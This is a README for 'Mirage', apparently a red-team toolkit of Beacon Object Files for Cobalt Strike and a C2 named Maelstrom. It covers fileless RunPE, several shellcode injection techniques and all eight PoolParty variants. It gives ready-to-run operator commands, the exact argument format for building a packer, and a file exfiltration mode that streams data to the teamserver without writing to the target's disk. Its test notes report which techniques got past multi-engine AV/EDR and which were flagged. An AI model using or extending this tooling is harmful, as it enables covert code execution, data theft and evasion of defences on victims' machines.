# Mirage

**Mirage** — fileless x64 **RunPE** and **shellcode injection** Beacon Object Files (COFF `.o`) with clean C source, prebuilt objects on [Releases](https://github.com/DonMorpheus/hypnos/releases/tag/objects), Python loader for **Maelstrom**, Cobalt Strike **Aggressor** script and a standalone argument packer for any BOF runner.

Part of [`hypnos`](https://github.com/DonMorpheus/hypnos). For authorized labs and systems you own. No C2 endpoints, tokens or live configs in this tree.

## What is inside

| Path | What it is |
|------|------------|
| `dist/runpe.x64.o` (`src/runpe.c`) | Fileless native **x64 EXE** mapper BOF. Reads an EXE on the operator machine, maps it in a suspended skeleton process in RAM, **captures stdout/stderr via a pipe** and optionally **exfils sequentially written files straight to teamserver loot** (`--exfil`) without writing them on the target disk. |
| `dist/inject.x64.o` (`src/inject.c`) | Shellcode injector BOF (`thread`, `ntcreate`, `apc`, `cascade`, `wth`, `p3`, `p3nt`). Maps shellcode via section (`NtMapViewOfSection`) to RX, no legacy `COMMAND_INJECT_SHELLCODE`. |
| `dist/pool_v1.x64.o` … `pool_v8.x64.o` | PoolParty BOFs for **all 8 variants (1–8)** built from C source, with `spawn` and `inject` modes behind one unified BOF entry point. |
| `mirage.py` | Python loader for **Maelstrom** (`mirage run`, `mirage spawn`, `mirage inject`). |
| `mirage.cna` | Cobalt Strike Aggressor script (`mirage-run`, `mirage-spawn`, `mirage-inject`). |
| `tools/pack_args.py` | Standalone CLI packer that writes a raw packed-argument file you can pass to `go` from any C2 / custom BOF runner. |
| `pool/` | PoolParty C sources for variants 1–8, headers and BSD 3-Clause license / third-party notices. |

## Build / prebuilt objects

Prebuilt `.o` files are **not tracked on `main`** — they live on the **[GitHub Release (`objects` tag)](https://github.com/DonMorpheus/hypnos/releases/tag/objects)** so the git tree stays source-only.

Either download `mirage_dist.zip` from that release and extract it **inside the `mirage/` directory** (it unpacks to `dist/runpe.x64.o`, `dist/inject.x64.o`, `dist/pool_v1.x64.o` … `dist/pool_v8.x64.o`), or build from source (Debian/Kali `gcc-mingw-w64-x86-64`, `python3`, `make`):

```bash
cd mirage
make clean && make
```

`make` writes the 10 `.o` files into `mirage/dist/`, which is the layout expected by `mirage.py` (`_dist_file`), `mirage.cna` and `tools/pack_args.py` documentation. `SHA256SUMS` on the release verifies the downloaded objects.

All `.o` files are compiled x86-64 COFF with Coffee import names (`__imp_BeaconPrintf`, `__imp_KERNEL32$*`, `__imp_NTDLL$NtQueryInformationProcess`, `__imp_MSVCRT$*` in PoolParty) and only `go` exported in the COFF symbol table. `tools/fold_pool_relocs.py` folds internal symbol relocations of `ld -r`-combined PoolParty objects to section symbols and compacts the symbol table, which is what COFF loaders such as Maelstrom/Cobalt Strike require to avoid trying to resolve internal function names externally.

## Quick start

### Maelstrom (`mirage.py`)

Load `mirage/mirage.py` as a Python module. The BOF `dist/` directory is resolved relative to `mirage.py`; set `MIRAGE_DIR=/path/to/mirage` in the environment if your module runner does not define `__file__`.

Paths to EXE / shellcode are read **from the operator machine**.

```bash
# RunPE: map native x64 EXE in RAM and print its stdout/stderr
mirage run /path/on/operator/tool.exe --tech cascade --timeout 20
mirage run /path/on/operator/tool.exe 'C:\Windows\System32\RuntimeBroker.exe' --tech apc arg1 "two words"

# Shellcode: spawn a skeleton and run shellcode
mirage spawn /path/on/operator/payload.bin thread
mirage spawn /path/on/operator/payload.bin p3 --block-dll
mirage spawn /path/on/operator/payload.bin cascade
mirage spawn /path/on/operator/payload.bin pool --variant 7

# Shellcode: inject into an existing PID
mirage inject <pid> /path/on/operator/payload.bin thread
mirage inject <pid> /path/on/operator/payload.bin wth
mirage inject <pid> /path/on/operator/payload.bin pool --variant 8
```

In **Maelstrom MOP** CLI (`tools/mop.py`):

```bash
mop script load /path/to/hypnos/mirage/mirage.py
python3 tools/mop.py task <sid> mirage run /tmp/tool.exe --tech cascade --timeout 15
python3 tools/mop.py task <sid> mirage spawn /tmp/sc.bin p3 --block-dll --confirm
python3 tools/mop.py task <sid> mirage inject <pid> /tmp/sc.bin wth --confirm
```

### Cobalt Strike (`mirage.cna`)

Load `mirage/mirage.cna` in Script Manager (`script_resource("dist/...")` resolves relative to the `.cna` file, keep `dist/` next to it). Beacon must be **x64**. Positional arguments (keep `<...>` without spaces or quote paths):

```text
mirage-run <local.exe> [skeleton.exe] [tech]
mirage-spawn <local.bin> [tech] [skel.exe] [poolVariant]
mirage-inject <pid> <local.bin> [tech] [poolVariant]
```

Examples:

```text
mirage-run C:\Temp\operator_tool.exe
mirage-spawn C:\Temp\payload.bin p3
mirage-spawn C:\Temp\payload.bin pool 7
mirage-inject 4242 C:\Temp\payload.bin wth
```

Notes for the `.cna` loader: RunPE args after `skeleton` (custom args and timeout/map/flags) are best set via `pack_args.py` if you need custom command-line arguments or non-default timeout. The `.cna` passes command args as empty by default and uses a 16-byte zero XOR key (BOF handles any 16-byte key; Python loader uses random XOR keys per run).

### Any other BOF runner (`tools/pack_args.py`)

Generate the exact packed argument buffer into a file and feed its bytes as BOF arguments to entry point **`go`** (x64 `.o`):

```bash
# RunPE BOF (runpe.x64.o)
python3 tools/pack_args.py runpe --exe tool.exe --tech cascade --timeout 15 --args "-flag value" -o runpe_args.bin

# Shellcode BOF (inject.x64.o)
python3 tools/pack_args.py shellcode --mode spawn --bin sc.bin --tech p3 --block-dll -o sc_args.bin
python3 tools/pack_args.py shellcode --mode inject --pid 1234 --bin sc.bin --tech wth -o sc_args.bin

# PoolParty BOF (pool_v3.x64.o) — --variant 1..8
python3 tools/pack_args.py shellcode --mode spawn --bin sc.bin --tech pool --variant 3 -o pool3_args.bin
```

## BOF 1 — `runpe.x64.o` (fileless RunPE with stdout capture)

Maps a native **x64 PE32+** EXE into a suspended skeleton process from RAM (section mapping via `NtMapViewOfSection` by default, plain `VirtualAllocEx`+`WPM` fallback with `--map va`) and reads its stdout/stderr through an anonymous pipe back to the console.

Features in the mapper and bootstrap:
- DIR64 / HIGHLOW base relocations, IAT resolution and a `LoadLibraryA` loop **inside the target process** so imported DLLs are mapped in the target (`iatMiss` count reported in summary).
- `.pdata` registered **in target process** via `RtlAddFunctionTable` — x64 SEH / C++ `try/catch` unwinding works.
- TLS callbacks executed in target process (`DLL_PROCESS_ATTACH`) before EntryPoint.
- Per-section page protections (`RX`/`RW`/`R` — no RWX pages left after setup) and `RX` for bootstrap stub pages.
- Anonymous pipe for stdout/stderr (`--timeout SEC`, default 20 s, range 1–60 s, output cap 64 KB). If the child EXE calls `ExitProcess`, it exits the **sacrificial skeleton process**, not your agent.

Techniques (`--tech`):

| Tech | How it starts the mapped EXE | Notes |
|------|-----------------------------|-------|
| `cascade` (**default**) | **Early Cascade**: pattern-scans local `ntdll.dll` for `g_pfnSE_DllLoaded` (`.mrdata`) and `g_ShimsEnabled` (`.data`, 7-byte `c6 05` + imm8=1 check), writes cookie-encoded callback (`SharedUserData` `0x7FFE0330` `_rotr64`), sets flag; stub in Shim Engine disables flag and queues **intra-process APC** on its own thread at `NtTestAlert`. | Avoids cross-process APC queueing and `SetThreadContext`. Falls back to `apc` if pattern lookup fails. |
| `apc` | EarlyBird `NtQueueApcThread` on the suspended main thread → `LdrInitializeThunk` runs → APC fires at `NtTestAlert` into our bootstrap. | Reliable on Win10/Win11 in testing. |
| `thread` | `CreateRemoteThread` directly to bootstrap (main skeleton thread stays suspended). | Works well on hardened hosts that block extra Coffee BOF threads. |
| `hollow` | Legacy `SetThreadContext` after `NtUnmapViewOfSection`. | Skips `LdrInitializeThunk` — **not for C++ CRT EXEs**, kept for comparison. |

Important design note: **do not write `PEB->ImageBaseAddress` to a section-mapped `MEM_MAPPED` base**. During testing on Windows 10/11, patching PEB `ImageBaseAddress` before process start caused instant `0xc0000005` in the child. Mirage leaves PEB image base untouched.

`--block-dll` flag adds `STARTUPINFOEX` mitigation policy `PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON` to skeleton creation. Only use it with EXEs whose imports are Microsoft system DLLs.

**Limits:** native x64 EXEs only. **Not for .NET EXEs** (use your C2's inline .NET assembly execution), **not for x86**, **not for interactive password prompts** (e.g. `runas.exe` reads password from interactive console — use token credential commands instead). PoolParty/C# RunPE not needed for PowerShell (use PowerShell hosting).

### RunPE `--exfil` (file exfiltration without touching target disk)

`mirage run <local.exe> --exfil` (field 6 flags containing `exfil`) hooks `CreateFileA` and `CreateFileW` through the IAT of the mapped EXE image and of `msvcrt.dll`/`ucrtbase.dll` in the child (so CRT `fopen`/`fwrite`/`fclose` are caught too). When the payload opens a path for `GENERIC_WRITE` (non-UNC/device paths), the IAT stub returns an anonymous pipe write handle instead of a disk file handle, and copies the filename into a shared parameter page. The BOF drains those pipes and streams the bytes straight to the Maelstrom teamserver with native `BeaconOutput` (`CALLBACK_FILE` → `CALLBACK_FILE_WRITE` chunks of 32 KiB → `CALLBACK_FILE_CLOSE`).

- **Zero target disk writes** for captured paths: files land in `data/loot/files/mirage_<basename>` on the teamserver and are logged with the usual `Started/Finished download of file` console messages.
- Pre-loaded CRT DLLs: suspended children do not have `msvcrt.dll` mapped yet, so the BOF briefly loads them via a temporary remote `LoadLibraryA` thread *before* patching their IAT and starting the main image entry point.
- Limits (by design): up to **4 captured files** per run and **4 MiB per file**, sequential `WriteFile` writes only (memory-mapped file writes or direct `NtWriteFile` syscalls are not intercepted). Works together with `--block-dll` and `--map section|va`. Cobalt Strike: pass `exfil` as the optional 5th argument (`flags`) to `mirage-run` in `mirage.cna`, or use `pack_args.py runpe ... --exfil`.

## BOF 2 — `inject.x64.o` (shellcode injector)

All techniques map shellcode into a **section object** written locally and mapped remotely (`NtMapViewOfSection`), then set `PAGE_EXECUTE_READ` — payload bytes are not written with cross-process `WriteProcessMemory` (except tiny bookkeeping pointers).

| Tech | Modes | How it works / requirements |
|------|-------|-----------------------------|
| `thread` (**default**) | spawn, inject | `CreateRemoteThread` to mapped shellcode. Most reliable default for PIC that spawns its own worker threads or returns. |
| `ntcreate` | spawn, inject | `NtCreateThreadEx` to mapped shellcode. |
| `apc` | spawn, inject | Spawn: EarlyBird `NtQueueApcThread` on suspended main thread + resume. Inject: `QueueUserAPC` on one opened thread of target PID. |
| `cascade` | spawn | Early Cascade (`g_pfnSE_DllLoaded` + `g_ShimsEnabled`, Shim Engine stub queues intra-process APC on `-2`). No cross-process APC. |
| `wth` | inject (also spawn) | **Waiting Thread Hijacking** — see below. |
| `p3` | spawn only | **Process Parameter Poisoning** — see below. Trigger: `CreateRemoteThread` on loader. |
| `p3nt` (alias `p3apc`) | spawn only | Same P³ delivery, trigger `NtCreateThreadEx` on loader. |

`--block-dll` flag is supported on `spawn` for `inject.x64.o` techniques.

### WTH (`wth`)

Based on Check Point / hasherezade research (Apr 2025), hardened for real targets:
- Enumerates threads via `NtQuerySystemInformation(SystemProcessInformation)` and picks `Waiting` threads with `WaitReason == WrQueue` (**15**) that are parked directly on a `syscall; ret` / `ret` stub (`ctx.Rip` check) with return address inside `ntdll.dll`.
- Opens thread handles with **only `THREAD_GET_CONTEXT`** (no `THREAD_SET_CONTEXT`, no `THREAD_SUSPEND_RESUME`). No `SuspendThread`, no `SetThreadContext`, no APC, no new threads.
- Targets up to **4** waiting threads; each gets its own tiny stub and its own saved-return slot in an RW page. An **atomic `lock xchg` once-flag** ensures the payload runs **exactly once** (on the first thread to wake). Every stub saves flags + all GP registers before calling payload and **restores them before jumping back to the original return address**.
- Re-verifies `RSP` right before writing the 8-byte stack return pointer (reduces TOCTOU window). Refuses self-PID and processes with **CET User Shadow Stack** enabled.
- **Payload must return via `ret`** (or run cleanly without blocking forever). Best for stage-0 loaders or returning PIC.

### P³ (`p3` / `p3nt`)

Based on Process Parameter Poisoning (SensePost, Jul 2026), with a pipe-fed stage to remove the null-byte and length limits of string parameters:
1. Builds a **null-free loader (~660 bytes)** via XOR-64 constants (verified to contain zero `0x00` bytes).
2. Places loader in **`STARTUPINFOW.lpReserved`** which Windows copies into `RTL_USER_PROCESS_PARAMETERS.ShellInfo` — the process **command line stays clean**.
3. Pre-writes first 4 KB of payload to the child's stdin pipe, spawns the process **unsuspended** (`CREATE_NO_WINDOW`), and waits ~350 ms so `LdrInitializeThunk` and standard handles initialize (running loader before loader init causes `0xc0000005`).
4. Locates `ShellInfo.Buffer` by a **self-verifying** scan of `RTL_USER_PROCESS_PARAMETERS` (length + byte match, no hardcoded `ShellInfo` offset).
5. Sets the parameter page protection to **`PAGE_EXECUTE_READWRITE`** — important: `ShellInfo` lives in process heap, and RX-only makes heap writes on that shared page fault and silently abort payloads that use heap SEH (observed with Donut). Loader itself executes on it and streams remaining shellcode bytes from stdin pipe via `ReadFile` to EOF into a local `VirtualAlloc`, then runs **local** `VirtualProtect` to RX and calls the shellcode with `rcx = NULL`.
6. Loader emits two 16-byte status records to stdout pipe; BOF verifies `pipeRead == payload size` (`loaderOK=1` in summary). Payload bytes never require cross-process VAEx/WPM.

## PoolParty BOFs (`pool_v1..v8.x64.o`)

All 8 PoolParty variants in C, callable via `tech = pool` (`pool_dispatch` wrapper handles `spawn` and `inject` and calls the variant with classic BeaconData args `pid` + shellcode bytes):

| Variant | SafeBreach technique | Notes |
|---------|----------------------|-------|
| `1` | **WorkerFactory StartRoutine overwrite** | **Invasive / experimental**: patches worker `StartRoutine` code bytes inside target `ntdll` and raises minimum worker count. Use only on sacrificial targets (verified executing on W10 `spawn`). |
| `2` | **Remote `TP_WORK` insertion** | Links forged `TP_WORK` into target pool high-priority task queue. Best on an **active** pool where queue is drained regularly (verified on active pool). |
| `3` | **Remote `TP_WAIT` insertion** | Local `TP_WAIT` template + `ZwAssociateWaitCompletionPacket` with duplicated IOCP + event signal (verified `spawn` and `inject`). |
| `4` | Remote `TP_IO` insertion | Creates temporary file on target for IO trigger (leaves small random filename artifact). |
| `5` | Remote `TP_ALPC` insertion | Temporary ALPC port. |
| `6` | Remote `TP_JOB` insertion | Job object. |
| `7` | **Remote `TP_DIRECT` insertion** (**default**) | Cleanest and most reliable default; no temp files. |
| `8` | Remote `TP_TIMER` insertion | Timer queue modification. |

**Spawn vs inject notes from testing:**
- `pool` `spawn` creates an unsuspended hidden `notepad.exe` skeleton, waits 700 ms for its default thread pool and runs the selected variant against it. Verified executing on Windows 10 for variants **1–8** (including all variants 1–8 test runs).
- On hardened multi-AV hosts (Windows 11 with multiple active AV engines), **spawning a child and immediately PoolParty-injecting into that fresh child** can trigger behavioral parent-child injection rules that kill the calling agent process. On such hosts, **use `pool` with `inject` into a pre-existing process** (PoolParty `inject` variants 7 and 8 executed cleanly on a Windows 11 test host with multiple AVs running), or start the target by a separate mechanism first and then `pool` `inject`.

## Exact binary argument format (write your own packer)

All integers little-endian. A packed buffer is:

```
[u32 field_count][field 0][field 1]...
field = [u32 field_len][field bytes]
```

### `runpe.x64.o` (`go`) — `field_count = 7` (fields 5–6 optional)

| Index | Field bytes |
|-------|-------------|
| 0 | `skeleton_exe` UTF-8 path + `\x00` |
| 1 | `target_cmdline_args` UTF-8 string + `\x00` (args passed to EXE command line; may be `\x00` only) |
| 2 | `tech` ASCII string + `\x00` (`cascade` / `apc` / `thread` / `hollow`) |
| 3 | `timeout_ms` — **4 raw bytes** uint32 LE |
| 4 | `16-byte XOR key || cipher(EXE)` where `cipher[i] = pe[i] ^ key[i % 16]` |
| 5 | `map_mode` ASCII + `\x00` (`section` or `va`; default section when omitted) |
| 6 | `flags` ASCII + `\x00` (`blockdll`, `exfil`, or `blockdll,exfil` comma-separated, or `\x00` alone) |

### `inject.x64.o` and `pool_v1..v8.x64.o` (`go`) — `field_count = 6` (field 5 optional)

| Index | Field bytes |
|-------|-------------|
| 0 | `mode` ASCII + `\x00` (`spawn` or `inject`) |
| 1 | `tech` ASCII + `\x00` (`thread`, `ntcreate`, `apc`, `cascade`, `wth`, `p3`, `p3nt` or `pool` for PoolParty `.o`) |
| 2 | `skeleton_exe` ASCII + `\x00` (for `pool`/`inject` spawn default `notepad.exe`; for `p3` default `notepad.exe`) |
| 3 | `pid` — **4 raw bytes** uint32 LE (for `inject`; `0` for `spawn`) |
| 4 | `16-byte XOR key || cipher(shellcode)` |
| 5 | `flags` ASCII + `\x00` (`blockdll` or `\x00`) |

BOF entry point is **`go`** for all objects. Objects are x86-64 COFF only.

## Testing summary (command-level live tests)

Tested live on Windows 10 Pro (HVCI on, third-party pool/anti-cheat driver running) and a Windows 11 host with multiple active third-party AV/EDR engines. Every command below was executed through **Maelstrom MOP (`mirage.py` / `pack_args.py` / `dist/*.x64.o`)** with a **proof file deleted before each command** and read back afterwards to confirm that specific command executed its payload:

| Command (via `mirage.py` / `pack_args.py`) | Result |
|---------------------------------------------|--------|
| `mirage inject <pid> /path/ret_pic.bin thread` | PASS (`state=done`, fresh proof written, target PID alive) |
| `mirage inject <pid> /path/ret_pic.bin wth` | PASS (`placed=2` threads, atomic once, payload written proof, target PID alive and healthy) |
| `mirage inject <pid> /path/ret_pic.bin --tech pool --variant 7` | PASS (PoolParty `TP_DIRECT` completed, proof written) |
| `mirage inject <pid> /path/ret_pic.bin pool --variant 2` | PASS (PoolParty `TP_WORK` insertion on active pool, proof written) |
| `mirage spawn /path/ret_pic.bin pool --variant 3` | PASS (`spawn` skeleton + PoolParty `TP_WAIT`, proof written, `done`) |
| `mirage spawn /path/ret_pic.bin pool --variant 1` | PASS (PoolParty V1 `StartRoutine` overwrite on spawned skeleton, payload executed, `done`) |
| `mirage run /path/cpp_test.exe --tech apc --timeout 8` (and `--tech cascade`) | PASS (`done`, captured stdout/stderr back to console, TLS callback value confirmed, C++ exception caught via `.pdata`, `exitCode=0`; also verified `--block-dll` on RunPE) |
| `mirage spawn /path/donut_sc.bin p3` (via `mirage.py`) | PASS (P³ pipe stage `pipeRead=284270/284270B` and Donut-wrapped EXE wrote proof with its args) |
| `pack_args.py shellcode --mode inject ...` (packed file fed directly to `inject.x64.o`) | PASS (correct `pid` field and execution, proof written) |
| `pack_args.py shellcode --mode spawn --tech p3` (packed file fed directly to `inject.x64.o`) | PASS |

| `mirage run /tmp/exfil_test.exe --exfil` (and `--exfil --map va --block-dll`) | PASS (`exfilFiles=2`, `exfilBytes=308800`, `cfIat=1`, `crtIat=3`; `CreateFileA` 200 KiB + CRT `fopen`/`fwrite` 101.6 KiB both arrived in teamserver loot `mirage_*` with **identical SHA-256** to the expected bytes, and `Test-Path` on target returned **False** for both original paths; session stayed healthy) |

PoolParty variants **4–8** were also verified executing payloads on Windows 10 (spawn and inject variants 7/8).

Additional honest notes:
- **`mirage.cna` (Cobalt Strike) was not executed against a live Cobalt Strike teamserver in this lab** (only Maelstrom is running here). It is written against the documented `bof_pack` (`"i"`, `"b"`, `"z"`), `openf`/`readb` and `beacon_inline_execute` API and uses the exact same BOF argument format verified above via `pack_args.py`. Review it in your CS setup if you use it.
- On a multi-AV Windows 11 host: WTH, P³ (`p3`, `p3 --block-dll`, `p3nt`) and PoolParty `inject` (variants 7 and 8) executed payloads without alerts that blocked execution in our lab. PoolParty `pool` `spawn` (spawning a fresh child and immediately PoolParty-injecting into it from the agent) was flagged by behavioral rules on that Windows 11 host — use `pool` `inject` into a pre-existing process there.
- PoolParty V1 is invasive (overwrites worker start code page in target process) — keep it for sacrificial targets.

## Credits and licenses

- Mirage RunPE/injector C code and scripts: MIT (part of `hypnos`, see root `LICENSE`).
- **PoolParty research and PoC**: [Alon Leviev, SafeBreach Labs](https://www.safebreach.com/blog/process-injection-using-windows-thread-pools) — **BSD 3-Clause** (`pool/LICENSE.BSD-3-Clause`, `pool/THIRD_PARTY_NOTICES.txt`).
- PoolParty variants 4–8 BOF adaptation and `PoolPartyBof.h` / `beacon.h` headers adapted from [`0xEr3bus/PoolPartyBof`](https://github.com/0xEr3bus/PoolPartyBof).
- **Early Cascade Injection**: Guido Miggelenbrink, [Outflank (Oct 2024)](https://www.outflank.nl/blog/2024/10/15/introducing-early-cascade-injection-from-windows-process-creation-to-stealthy-injection/) (concept / pattern reference; our BOF implements our own C BOF scanner and stub).
- **Waiting Thread Hijacking**: [hasherezade / Check Point Research (Apr 2025)](https://research.checkpoint.com/2025/waiting-thread-hijacking/).
- **Process Parameter Poisoning**: Max Hirschberger & Ogulcan Ugur, [SensePost (Jul 2026)](https://sensepost.com/blog/2026/process-parameter-poisoning/) (and earlier related command-line/env work by modexp noted by researchers).
